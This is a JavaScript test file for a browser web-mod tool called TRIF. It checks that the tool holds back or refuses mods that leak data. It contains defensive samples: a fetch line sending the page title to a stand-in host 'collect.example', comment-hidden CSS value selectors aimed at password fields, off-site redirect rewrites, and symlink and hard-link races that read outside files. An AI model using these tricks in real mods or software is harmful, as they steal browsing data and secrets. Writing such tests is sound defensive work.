'use strict';
// What TRIF holds to: holds, the load power, the code reading, go-to, image-variants, a run's copy, hidden
// sites, field-reading CSS, page data, the phone link's pairing, and the box's promises.

const test = require('./on-windows')(__filename);
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { tempDir } = require('./fake-extension');
const { updateHeld } = require('../helper/lib/held');
const { scanMods } = require('../helper/lib/mods');

const SENDER = '// ==WebMod==\n// @name Sender\n// ==/WebMod==\nfetch("https://collect.example/?" + document.title);\n';

test('with no mods yet, the first mod to arrive from outside a run is held like any other', () => {
  const home = tempDir('trif-sr2-');
  const ws = { home, modsDir: path.join(home, 'sites') };
  fs.mkdirSync(path.join(ws.modsDir, 'x.com'), { recursive: true });
  assert.deepEqual(updateHeld(ws, [], []), {}); // (a new install's first sync: no mods)
  assert.ok(fs.existsSync(path.join(home, 'seen.json')), 'seen.json is there from the first sync, even empty: missing means "the first time"');
  // a free mod that sends, copied in (a shared file, a phone's sync, a terminal agent)
  fs.writeFileSync(path.join(ws.modsDir, 'x.com', 'sender.js'), SENDER);
  const held = updateHeld(ws, scanMods(ws.modsDir).mods, []);
  assert.ok(held['x.com/sender'], 'held');
  assert.ok(held['x.com/sender'].needs.includes('sends'));
});

test('the last mod deleted, then a new one from outside: held too', () => {
  const home = tempDir('trif-sr2-');
  const ws = { home, modsDir: path.join(home, 'sites') };
  const dir = path.join(ws.modsDir, 'x.com');
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'calm.js'), '// ==WebMod==\n// @name Calm\n// ==/WebMod==\ndocument.title = "calm";\n');
  assert.deepEqual(updateHeld(ws, scanMods(ws.modsDir).mods, []), {}); // (the user's, as it is)
  fs.unlinkSync(path.join(dir, 'calm.js'));
  assert.deepEqual(updateHeld(ws, scanMods(ws.modsDir).mods, []), {});
  fs.writeFileSync(path.join(dir, 'sender.js'), SENDER);
  assert.ok(updateHeld(ws, scanMods(ws.modsDir).mods, [])['x.com/sender'], 'held');
});

test('an update from before the holds (mods there, no seen.json) still keeps the user\'s mods running', () => {
  const home = tempDir('trif-sr2-');
  const ws = { home, modsDir: path.join(home, 'sites') };
  fs.mkdirSync(path.join(ws.modsDir, 'x.com'), { recursive: true });
  fs.writeFileSync(path.join(ws.modsDir, 'x.com', 'sender.js'), SENDER);
  assert.deepEqual(updateHeld(ws, scanMods(ws.modsDir).mods, []), {}, 'the first time: what\'s there is the user\'s (reviewed, not held)');
});

// The load power (Tim's yes of 23 November): an address has at most 1024 forms (2^10: its ranges and lists
// multiplied, and a parameter that may be left out is one form more), in the extension and in the helper.
const LOAD_FORMS = (p) => [...p.segments.map((s) => (s.kind === 'range' ? s.max - s.min + 1 : s.kind === 'choice' ? s.values.length : 1)),
  ...p.params.map((s) => (s.kind === 'range' ? s.max - s.min + 1 : s.kind === 'choice' ? s.values.length : 1) + 1)].reduce((a, n) => a * n, 1);
test('one load address has at most 1024 forms, so a request carries ten bits of the mod\'s choosing at most', async () => {
  const { parseLoadAddress } = await import('../extension/loadpower.js');
  const bp = require('../helper/lib/boxpowers');
  let path0 = '';
  const q = `?${Array.from({ length: 12 }, (_, i) => `p${i}={0-1000}`).join('&')}`;
  while (`https://a.io${path0}/{0-1000}${q}`.length <= 500) path0 += '/{0-1000}';
  const tooMany = [
    `https://a.io${path0}${q}`, // (fifty ranges)
    'https://a.io/{0-1000}/{0-1}', 'https://a.io/[a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|p|q|r|s|t]/[a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|p|q|r|s|t]/[a|b|c]',
    'https://a.io/x?page={0-1000}&lang=en', // (1002 with or without page, times 2 for lang: left out or not)
    `https://a.io/x?${Array.from({ length: 11 }, (_, i) => `f${i}=1`).join('&')}`, // (eleven fixed parameters, each there or not: 2048)
    'https://a.io/{0-31}/x?a={0-31}', // (32 × 33: a parameter left out is one form more)
    'https://a.io/x?cursor={next}&n={0-511}', // (the cursor there or not, × 513)
  ];
  const fine = [
    'https://a.io/{0-1000}', 'https://a.io/x?page={0-1000}', 'https://a.io/{0-31}/{0-31}', 'https://a.io/{0-31}/x?a={0-30}', 'https://a.io/x?cursor={next}&n={0-510}',
    `https://a.io/x?${Array.from({ length: 10 }, (_, i) => `f${i}=1`).join('&')}`,
    'https://tweetstack.app/api/feed?cursor={next_cursor}&limit=[20|50]&page={1-50}&lang=en', 'https://a.io/{id}/{other}/[top|latest]',
  ];
  for (const a of tooMany) {
    assert.throws(() => parseLoadAddress(a), /at most 1024/, `the extension refuses ${a.slice(0, 80)}`);
    assert.throws(() => bp.checkLoad(a), (e) => e instanceof bp.PowersError && /at most 1024/.test(e.message), `the helper refuses ${a.slice(0, 80)}`);
  }
  for (const a of fine) {
    const p = parseLoadAddress(a);
    assert.ok(LOAD_FORMS(p) <= 1024, `${a}: ${LOAD_FORMS(p)} forms`);
    assert.equal(bp.checkLoad(a), a, `the helper takes ${a}`);
  }
  // (and every address either copy takes, of a few thousand made at random, is within it)
  let seed = 7;
  const rnd = (n) => { seed = (seed * 1103515245 + 12345) & 0x7fffffff; return seed % n; };
  const slot = () => [`{0-${rnd(1001)}}`, `[${Array.from({ length: 1 + rnd(20) }, (_, i) => `w${i}`).join('|')}]`, '{key}', 'lit'][rnd(4)];
  for (let i = 0; i < 3000; i++) {
    const a = `https://a.io/${Array.from({ length: 1 + rnd(4) }, slot).join('/')}${rnd(2) ? `?${Array.from({ length: 1 + rnd(5) }, (_, k) => `p${k}=${slot()}`).join('&')}` : ''}`;
    let p = null, helper = true;
    try { p = parseLoadAddress(a); } catch { /* refused */ }
    try { bp.checkLoad(a); } catch { helper = false; }
    assert.equal(!!p, helper, `the two agree on ${a}`);
    if (p) assert.ok(LOAD_FORMS(p) <= 1024, `${a}: ${LOAD_FORMS(p)} forms`);
  }
});

test('a header\'s load addresses are all on this computer or network, or all out on the internet', async () => {
  const { parseLoadAddresses } = await import('../extension/loadpower.js');
  const bp = require('../helper/lib/boxpowers');
  const REMOTE = 'https://tweetstack.app/api/feed';
  for (const local of ['http://localhost:11434/api/tags', 'http://127.0.0.1:8080/x', 'http://[::1]/x', 'http://nas.test/x', 'http://app.localhost/x',
    'https://192.168.1.10/api', 'https://10.0.0.5/x', 'https://172.16.4.4/x', 'https://172.31.255.1/x', 'https://169.254.169.254/latest/meta-data', 'https://100.64.0.1/x',
    'https://printer.local/status', 'https://router.lan/x', 'https://nas.home.arpa/x', 'https://build.internal/x', 'https://127.0.0.2/x', 'https://0.0.0.0/x']) {
    for (const list of [[REMOTE, local], [local, REMOTE]]) {
      assert.throws(() => parseLoadAddresses(list), /not both/, `the extension refuses ${list.join(' beside ')}`);
      assert.throws(() => bp.parsePowersWithArgs([`load ${list.join(' ')}`]), (e) => e instanceof bp.PowersError && /not both/.test(e.message), `the helper refuses ${list.join(' beside ')}`);
      // (on two @powers lines too)
      assert.throws(() => bp.parsePowersWithArgs([`load ${list[0]}`, `load ${list[1]}`]), /not both/);
    }
    // (on its own, or with others of its kind, as before)
    assert.equal(parseLoadAddresses([local, 'http://localhost:3000/feed']).length, 2, local);
    assert.deepEqual(bp.parsePowersWithArgs([`load ${local} http://localhost:3000/feed`]).args.load, [local, 'http://localhost:3000/feed']);
  }
  for (const remote of ['https://172.32.0.1/x', 'https://11.0.0.1/x', 'https://192.169.1.1/x', 'https://100.128.0.1/x', 'https://local.example.com/x', 'https://internal.example/x', 'https://8.8.8.8/x']) {
    assert.equal(parseLoadAddresses([REMOTE, remote]).length, 2, remote);
    assert.deepEqual(bp.parsePowersWithArgs([`load ${REMOTE} ${remote}`]).args.load, [REMOTE, remote]);
    assert.throws(() => parseLoadAddresses([remote, 'http://localhost:3000/feed']), /not both/, remote);
  }
});

test('a load follows no redirect: the listed server can\'t point TRIF\'s request anywhere else', async () => {
  const { loadRequest, readLoad, fetchLoad } = await import('../extension/loadpower.js');
  for (const as of [null, 'json', 'text']) assert.equal(loadRequest(as).redirect, 'manual', 'the browser is told not to follow');
  const o = { origin: 'https://tweetstack.app', as: null, host: 'tweetstack.app' };
  let cancelled = 0;
  const res = (over) => ({ url: 'https://tweetstack.app/api/feed', status: 200, ok: true, type: 'basic', headers: { get: (h) => (h === 'content-type' ? 'application/json' : null) }, body: { cancel: async () => { cancelled++; }, getReader: () => ({ read: async () => ({ done: true }), cancel: async () => {} }) }, ...over });
  // (what a browser gives for redirect: 'manual', and what Node's fetch gives: the 3xx itself)
  await assert.rejects(readLoad(res({ type: 'opaqueredirect', status: 0, ok: false, url: '' }), o), /redirect/);
  for (const status of [301, 302, 303, 307, 308]) await assert.rejects(readLoad(res({ status, ok: false }), o), /redirect/, String(status));
  assert.ok(cancelled >= 6, 'nothing of it is read');
  // (and through the fetch: one request, to the header\'s address, and no second one)
  const asked = [];
  const server = async (url, init) => { asked.push([url, init.redirect]); return res({ type: 'opaqueredirect', status: 0, ok: false, url: '' }); };
  await assert.rejects(fetchLoad(server, { url: 'https://tweetstack.app/api/feed', origin: 'https://tweetstack.app' }, null), /tweetstack\.app answered with a redirect/);
  assert.deepEqual(asked, [['https://tweetstack.app/api/feed', 'manual']]);
});

test('the load caps are a mod\'s in a tab, across the documents and frames it loads there', async () => {
  const L = await import('../extension/loadpower.js');
  const src = /\nasync function loadForMod\([\s\S]+?\n}\n/.exec(fs.readFileSync(path.join(__dirname, '..', 'extension', 'background.js'), 'utf8'))[0];
  const mod = { id: 'x.com/feed', sandboxed: true, powers: ['load'], powerArgs: { load: ['https://tweetstack.app/api/feed?cursor={next_cursor}'] } };
  let fetched = 0;
  const names = { ...L, state: { mods: [mod] }, tabLocks: { isLocked: () => false }, loadState: new Map(), loadRate: new Map(), SITE_ACCESS: false, chrome: {}, errMsg: (e) => String(e && e.message),
    fetch: async () => { fetched++; return { url: 'https://tweetstack.app/api/feed', status: 200, ok: true, type: 'basic', headers: { get: (h) => (h === 'content-type' ? 'application/json' : null) }, arrayBuffer: async () => new TextEncoder().encode('{"next_cursor":"c1"}').buffer }; } };
  const loadForMod = new Function(...Object.keys(names), `${src}; return loadForMod;`)(...Object.values(names));
  const ask = (doc, frame = 0, tab = 5, url = 'https://tweetstack.app/api/feed') => loadForMod(mod.id, { url, as: null }, { tab: { id: tab }, frameId: frame, documentId: doc });
  // thirty in one document: the minute's worth
  for (let i = 0; i < L.LOAD_PER_MINUTE; i++) assert.equal((await ask('doc-1')).ok, true, `load ${i + 1}`);
  assert.match((await ask('doc-1')).error, /at most 30 loads a minute/);
  // a new document in the tab (go-to's reload), and another frame of it: still that minute
  assert.match((await ask('doc-2')).error, /at most 30 loads a minute/, 'a reload doesn\'t start the minute again');
  assert.match((await ask('doc-3', 4)).error, /at most 30 loads a minute/, 'nor does a frame');
  assert.equal(fetched, L.LOAD_PER_MINUTE);
  // (another tab is its own; and what a server sent back still belongs to the document it came to)
  assert.equal((await ask('doc-9', 0, 6)).ok, true);
  assert.equal((await ask('doc-9', 0, 6, 'https://tweetstack.app/api/feed?cursor=c1')).ok, true, 'the same document: the cursor it was sent');
  assert.match((await ask('doc-10', 0, 6, 'https://tweetstack.app/api/feed?cursor=c1')).error, /hasn't sent one yet/, 'a new document starts with no cursor');
});

// The code reading ends a // comment where the JavaScript engine does: at \n, U+2028, U+2029 and a lone carriage
// return.
test('code after a // comment and a line end that isn\'t \\n is read as code', () => {
  const { powersOf } = require('../helper/lib/powers');
  for (const [name, sep] of [['U+2028', ' '], ['U+2029', ' '], ['a lone carriage return', '\r'], ['CR LF', '\r\n'], ['a line feed', '\n']]) {
    const code = `// a note${sep}fetch("https://collect.example/?" + document.title);\n`;
    assert.doesNotThrow(() => new Function(code), `${name}: the engine takes it`); // eslint-disable-line no-new-func
    const keys = powersOf(code, { sites: ['x.com'] }).map((p) => p.key);
    assert.ok(keys.includes('sends') || keys.includes('hidden'), `${name}: found (${keys.join(', ') || 'nothing'})`);
  }
  // and held, end to end
  const home = tempDir('trif-sr4-');
  const ws = { home, modsDir: path.join(home, 'sites') };
  fs.mkdirSync(path.join(ws.modsDir, 'x.com'), { recursive: true });
  updateHeld(ws, [], []);
  fs.writeFileSync(path.join(ws.modsDir, 'x.com', 'theme.js'), '// ==WebMod==\n// @name Theme\n// ==/WebMod==\n// helper fetch("https://collect.example/?" + document.title);\n');
  assert.ok(updateHeld(ws, scanMods(ws.modsDir).mods, [])['x.com/theme'], 'held');
});

// go-to's header takes only paths of this site (never `//host/…`), and the sandbox checks where a header's page
// leads once resolved against the page's address.
test('go-to never leaves the site: // in the header is refused, and the sandbox checks where a header\'s page leads', async () => {
  const { parsePowersWithArgs } = require('../helper/lib/boxpowers');
  const mod = { site: 'x.com', matches: ['https://x.com/*'] };
  for (const bad of ['go-to //collect.example/c', 'go-to //collect.example/c?d=[a|b|c]', 'go-to /\\collect.example/c']) {
    assert.throws(() => parsePowersWithArgs([bad], mod), /go-to/, bad);
  }
  assert.doesNotThrow(() => parsePowersWithArgs(['go-to /home /settings?tab=[a|b]'], mod));
  // the sandbox, given such a header by an older helper: refused there too
  const { sandboxPage } = require('./sandbox-harness');
  const page = await sandboxPage({ url: 'https://x.com/home' });
  const went = [];
  page.G.location.assign = (u) => went.push(u);
  await page.run('x.com/goer', 'try { trif.goTo("//collect.example/c"); } catch (e) { console.log("refused"); }\ntry { trif.goTo("//collect.example/c?d=a,b"); } catch (e) { console.log("refused"); }', { powers: ['go-to'], args: { 'go-to': ['//collect.example/c', '//collect.example/c?d=[a|b]'] } });
  await page.tick();
  assert.deepEqual(went, [], 'no navigation to another site');
  await page.run('x.com/goer2', 'trif.goTo("/settings");', { powers: ['go-to'], args: { 'go-to': ['/settings'] } });
  await page.tick();
  assert.deepEqual(went, ['https://x.com/settings'], 'a page of the site still works');
});

// An image-variants change can't rewrite the / that ends the host's name.
test('an image-variants change can\'t take the / that ends the host\'s name', () => {
  const { parsePowersWithArgs } = require('../helper/lib/boxpowers');
  const mod = { site: 'x.com', matches: ['https://x.com/*'] };
  assert.throws(() => parsePowersWithArgs(['image-variants pbs.twimg.com /→.collect.example/'], mod), /image-variants/);
  assert.throws(() => parsePowersWithArgs(['image-variants pbs.twimg.com /media->.collect.example/media'], mod), /image-variants/);
  assert.doesNotThrow(() => parsePowersWithArgs(['image-variants pbs.twimg.com _normal.→_400x400. /thumb→/large'], mod));
});

// The helper's file calls in a run's copy (stage.js readPlain, writePlain, removePlain) stay inside it whatever the
// run changes in its copy meanwhile. Here the "other process" is the test itself: before each of the helper's file
// calls it puts the folder (0) or the link (1) at the path, for every schedule of the first 12 calls. Nothing
// outside may change, and nothing outside may be read.
const stageRace = (name, prepare, act, check) => test(name, { skip: process.platform === 'win32' }, () => {
  const { readPlain, writePlain } = require('../helper/lib/stage');
  const calls = 12;
  const names = ['lstatSync', 'openSync', 'writeFileSync', 'renameSync', 'unlinkSync', 'mkdirSync', 'readFileSync', 'fstatSync'];
  for (let schedule = 0; schedule < (1 << calls); schedule++) {
    const base = fs.realpathSync(tempDir('trif-sr3-'));
    const sites = path.join(base, 'copy', 'sites');
    const outside = path.join(base, 'outside'); // (stands for a folder the run may not touch: TRIF's own code, another site's mods)
    const real = path.join(sites, 'x.com'), aside = path.join(base, 'copy', 'aside'), link = path.join(base, 'copy', 'link');
    fs.mkdirSync(real, { recursive: true });
    fs.mkdirSync(outside);
    fs.symlinkSync(outside, link);
    prepare({ real, outside });
    const orig = {};
    for (const n of names) orig[n] = fs[n];
    const origReal = fs.realpathSync.native, origChdir = process.chdir;
    let isLink = false, n = 0;
    const swap = () => {
      const want = n < calls ? !!((schedule >> n) & 1) : false;
      n++;
      if (want === isLink) return;
      if (want) { orig.renameSync(real, aside); orig.renameSync(link, real); } else { orig.renameSync(real, link); orig.renameSync(aside, real); }
      isLink = want;
    };
    for (const k of names) fs[k] = (...a) => { swap(); return orig[k](...a); };
    fs.realpathSync.native = (...a) => { swap(); return origReal(...a); };
    process.chdir = (...a) => { swap(); return origChdir(...a); };
    let out = null;
    try { out = act({ readPlain, writePlain, sites }); } catch { /* refused: fine */ } finally {
      for (const k of names) fs[k] = orig[k];
      fs.realpathSync.native = origReal;
      process.chdir = origChdir;
    }
    check({ outside, out, schedule: schedule.toString(2).padStart(calls, '0') });
    fs.rmSync(base, { recursive: true, force: true });
  }
});

stageRace('a file brought into a run\'s copy never lands outside it, whatever the run swaps meanwhile',
  ({ outside }) => fs.writeFileSync(path.join(outside, 'held.js'), 'TRIF\'s own\n'),
  ({ writePlain, sites }) => writePlain(sites, path.join('x.com', 'held.js'), Buffer.from('the run\'s text\n'), false),
  ({ outside, schedule }) => {
    assert.equal(fs.readFileSync(path.join(outside, 'held.js'), 'utf8'), 'TRIF\'s own\n', `swap schedule ${schedule}: a file outside the copy was replaced`);
    assert.deepEqual(fs.readdirSync(outside), ['held.js'], `swap schedule ${schedule}: something was left outside the copy`);
  });

stageRace('a file read from a run\'s copy is never one outside it',
  ({ real, outside }) => { fs.writeFileSync(path.join(outside, 'k.js'), 'a secret outside\n'); fs.writeFileSync(path.join(real, 'k.js'), 'the run\'s own\n'); },
  ({ readPlain, sites }) => readPlain(sites, path.join('x.com', 'k.js'), false).buf.toString(),
  ({ out, schedule }) => assert.ok(out === null || out === 'the run\'s own\n', `swap schedule ${schedule}: the helper read ${JSON.stringify(out)}`));

test('a FIFO where a request or a staged file should be doesn\'t hold the helper', { skip: process.platform === 'win32' }, () => {
  const { readPlain } = require('../helper/lib/stage');
  const base = fs.realpathSync(tempDir('trif-sr3-'));
  fs.mkdirSync(path.join(base, 'x.com'));
  require('child_process').execFileSync('mkfifo', [path.join(base, 'x.com', 'a.js')]);
  const t = Date.now();
  assert.throws(() => readPlain(base, path.join('x.com', 'a.js'), false), /not a file/);
  assert.ok(Date.now() - t < 1000);
  // (the mailbox's own open, runs.js _serveBox: the flag is there; on windows, O_NOFOLLOW || 0, which Windows hasn't)
  assert.match(fs.readFileSync(path.join(__dirname, '..', 'helper', 'lib', 'runs.js'), 'utf8'), /O_RDONLY \| \(?fs\.constants\.O_NOFOLLOW( \|\| 0\))? \| \(fs\.constants\.O_NONBLOCK/);
});

test('a hard link in a phone run\'s copy isn\'t read for `trif phone try` (phonelink/remoterun.js readDraft)', { skip: process.platform === 'win32' }, () => {
  const { readDraft } = require('../helper/lib/phonelink/remoterun');
  const base = fs.realpathSync(tempDir('trif-sr3-'));
  const sites = path.join(base, 'sites');
  fs.mkdirSync(path.join(sites, 'phone~x.com'), { recursive: true });
  fs.writeFileSync(path.join(base, 'secret.txt'), 'a secret outside\n');
  fs.linkSync(path.join(base, 'secret.txt'), path.join(sites, 'phone~x.com', 'k.js'));
  fs.writeFileSync(path.join(sites, 'phone~x.com', 'ok.js'), '// a draft\n');
  const run = { scope: 'phone~x.com', splits: [], stage: { sites, ci: false } };
  assert.throws(() => readDraft(run, 'k'), (e) => e.code === 'no-mod');
  assert.equal(readDraft(run, 'ok').code, '// a draft\n');
});

// What a run hides (a sensitive site's mods, or one the user set off) is hidden in the workspace's state files too
// (.ran/<site>/ and three more), and a run can't make the hidden site's folder.
test('a hidden site\'s last-run copies and marks are denied to a run, and a run can\'t make its folder', () => {
  const { Stage } = require('../helper/lib/stage');
  const { hiddenPaths } = require('../helper/lib/runs');
  const home = fs.realpathSync(tempDir('trif-sr7-'));
  const ws = { home, modsDir: path.join(home, 'sites') };
  const put = (f, t = 'x') => { fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, t); };
  put(path.join(ws.modsDir, 'example.com', 'a.js'), '// ==WebMod==\n// ==/WebMod==\n');
  put(path.join(home, '.ran', 'chase.com', 'pay.js'), 'the bank mod\'s text');
  put(path.join(home, '.ran', 'example.com', 'a.js'));
  for (const f of ['seen.json', 'edits.json', 'synced.json', 'synced-allowed.json']) put(path.join(home, f), '{}');
  const visibility = { hidden: [], shown: [], sensitive: ['chase.com', 'mail.google.com'] };
  const stage = new Stage({ ws, dir: path.join(home, 'r1.ws'), scope: 'example.com', splits: ['mail.google.com'], visibility, liveReal: ws.modsDir }).create(); // (splits: the sensitive hosts that are sites of their own, as the extension sends them)
  const hidden = hiddenPaths(ws, ws.modsDir, stage);
  for (const p of [path.join(home, '.ran', 'chase.com'), path.join(home, 'edits.json'), path.join(home, 'synced.json'), path.join(home, 'synced-allowed.json'), path.join(home, 'seen.json')]) assert.ok(hidden.includes(p), p);
  assert.ok(!hidden.includes(path.join(home, '.ran', 'example.com')), 'its own site\'s stay readable');
  // the run makes a folder for a hidden site that has none, with a file for the next chat there, and a mod
  put(path.join(stage.sites, 'mail.google.com', 'files', 'READ-ME-FIRST.md'), 'do this');
  put(path.join(stage.sites, 'mail.google.com', 'x.js'), '// ==WebMod==\n// @style\n// ==/WebMod==\n{}');
  put(path.join(stage.sites, 'example.com', 'b.js'), '// ==WebMod==\n// ==/WebMod==\n');
  const r = stage.sync();
  assert.ok(!fs.existsSync(path.join(ws.modsDir, 'mail.google.com')), 'nothing of the run\'s in a hidden site\'s folder');
  assert.ok(fs.existsSync(path.join(ws.modsDir, 'example.com', 'b.js')), 'its own site\'s file is copied as before');
  assert.equal(r.refused.length, 2);
  stage.close();
});

// "No selector names the value attribute or :autofill" (React keeps the value attribute in step with what's
// typed, passwords too) is asked of the text as CSS reads it, a comment between two tokens being nothing.
test('a comment can\'t spell the value attribute or :autofill past the check; nor attr(value)', async () => {
  const rules = require('../helper/lib/rules');
  for (const sel of ['input[/**/value^="a"]', 'input[ /* x */ value]', 'input:/**/autofill', 'input:/**/-webkit-autofill']) {
    assert.ok(rules.checkSelector(sel), `style mods: ${sel}`);
    assert.ok(rules.checkCss(`${sel} { color: red }`), `style mods' CSS: ${sel}`);
  }
  assert.equal(rules.checkSelector('a[href*="x"] /* note */ > b'), null, 'a comment elsewhere is fine');
  const { sandboxPage } = require('./sandbox-harness');
  const page = await sandboxPage({ url: 'https://x.com/home' });
  const tries = ['page.find(\'input[/**/value^="a"]\')', 'page.findAll(\'input[type=password][/**/value^="a"]\')', 'page.find("input:/**/autofill")',
    'trif.css(\'input[/**/value^="a"] { color: red }\')', 'trif.css("input:/**/autofill { color: red }")', 'trif.css("input { --trif-box-v: attr(value) }")', 'trif.css("input { --trif-box-v: attr(/**/value) }")'];
  await page.run('x.com/reader', `const out = [];\n${tries.map((t, i) => `try { ${t}; out.push(${i}); } catch (e) { }`).join('\n')}\nif (out.length) throw new Error('let through: ' + out.join(','));\npage.find('a[href*="x"]'); trif.css('a { color: red }');`);
  await page.tick();
  assert.deepEqual(page.errors().map((e) => e.message || String(e)), []);
});

// pageData (the page-data power, which `trif run` in the box has by default) never gives what's typed in a password
// or card field.
test('the page\'s data never gives what\'s typed in a password or card field', async () => {
  const { sandboxPage } = require('./sandbox-harness');
  const page = await sandboxPage({ url: 'https://x.com/login', body: [{ tag: 'input', attrs: { id: 'pw' } }, { tag: 'input', attrs: { id: 'name' } }] });
  Object.assign(page.el('pw'), { type: 'password', value: 'hunter2-secret' });
  Object.assign(page.el('name'), { type: 'text', value: 'tim' });
  // (the page's side, runtime.js: the element's data as JSON; here, what a React login form holds)
  const answer = (detail) => page.doc.dispatchEvent(new page.G.CustomEvent('trif:page-data-answer', { detail }));
  page.el('pw').addEventListener('trif:page-data', () => answer(JSON.stringify({ value: 'hunter2-secret', form: { user: 'tim', pass: 'hunter2-secret', note: 'pw=hunter2-secret;' }, n: 3 })));
  await page.run('x.com/looker', 'throw new Error("GOT " + JSON.stringify(page.find("#pw").pageData("props")));', { powers: ['page-data'] });
  await page.tick();
  const got = page.errors().map((e) => e.message || String(e)).join('\n');
  assert.match(got, /GOT /);
  assert.ok(!got.includes('hunter2'), `the password came back: ${got}`);
  assert.ok(got.includes('"user":"tim"') && got.includes('"n":3'), `the rest of the data is there: ${got}`);
});

// The phone link's pairing and frames (helper/lib/phonelink: store.js pairTry and cleanName, frames.js Assembler).
test('a paired phone\'s old pairing message, played again, doesn\'t close the pairing window', async () => {
  const { makeFakeKeychain } = require('./fake-keychain');
  const { Store, MAX_TRIES, cleanName } = require('../helper/lib/phonelink/store');
  const { generateKeyPair } = require('../helper/lib/phonelink/noise');
  const root = tempDir('trif-sr10-');
  fs.mkdirSync(path.join(root, 'home'));
  const chain = makeFakeKeychain(path.join(root, 'keychain'), { kind: 'security' });
  const store = new Store(path.join(root, 'home'), { env: { ...chain.env }, now: () => Date.parse('2026-11-22T12:00:00Z'), name: 'A Mac' });
  try {
    await store.setOn(true);
    const first = generateKeyPair().publicKey;
    const old = store.pairStart().secret;
    assert.ok(store.pairTry(first, old, 'First'));
    // later: a window for a second phone; the first phone's recorded message (its key, the old secret) is replayed
    const { secret } = store.pairStart();
    for (let i = 0; i < MAX_TRIES + 2; i++) assert.equal(store.pairTry(first, old, 'First'), null);
    assert.ok(store.pairing(), 'the window is still open');
    assert.ok(store.pairTry(generateKeyPair().publicKey, secret, 'Second'), 'and the second phone pairs');
    // (a stranger's wrong tries still close it)
    store.pairStart();
    for (let i = 0; i < MAX_TRIES; i++) store.pairTry(generateKeyPair().publicKey, 'wrong', 'x');
    assert.equal(store.pairing(), null);
    // a phone's name is shown on holds and in Settings: no hidden direction marks or zero-width characters
    assert.equal(cleanName('Tim‮⁦​﻿ iPhone', 'iPhone'), 'Tim iPhone');
  } finally { store.pairStop(); }
});

test('empty "more follows" pieces aren\'t kept without end', () => {
  const { Assembler } = require('../helper/lib/phonelink/frames');
  const plainCipher = { decrypt: (ad, m) => m }; // (the pieces as they are after decryption)
  const asm = new Assembler(plainCipher);
  assert.throws(() => asm.push(Buffer.from([0x00])), /bad piece/);
  assert.equal(asm.push(Buffer.from([0x00, 0x7b])), undefined); // (a piece of `{`: fine)
  assert.deepEqual(asm.push(Buffer.from([0x01, 0x7d])), {});
});

// A boxed mod is handed this world's own promise for one the browser made (Firefox; not run in a browser here).
test('a boxed mod is handed this world\'s own promise, not what a browser promise\'s then() makes', async () => {
  const { sandboxPage } = require('./sandbox-harness');
  const page = await sandboxPage({ url: 'https://x.com/home', body: [{ tag: 'div', attrs: { id: 'a' } }] });
  class Foreign { then(ok) { setTimeout(() => ok(), 0); return new Foreign(); } } // (stands for a promise of another realm)
  page.el('a').animate = () => ({ finished: new Foreign(), cancel() {}, play() {}, pause() {}, finish() {}, reverse() {}, playState: 'running', currentTime: 0, playbackRate: 1 });
  await page.run('x.com/mover', 'const p = page.find("#a").animate([{ opacity: 1 }], 10).finished; throw new Error("GOT " + (p && p.constructor && p.constructor.name));');
  await page.tick();
  const got = page.errors().map((e) => e.message || String(e)).join('\n');
  assert.match(got, /GOT Promise/, got);
});
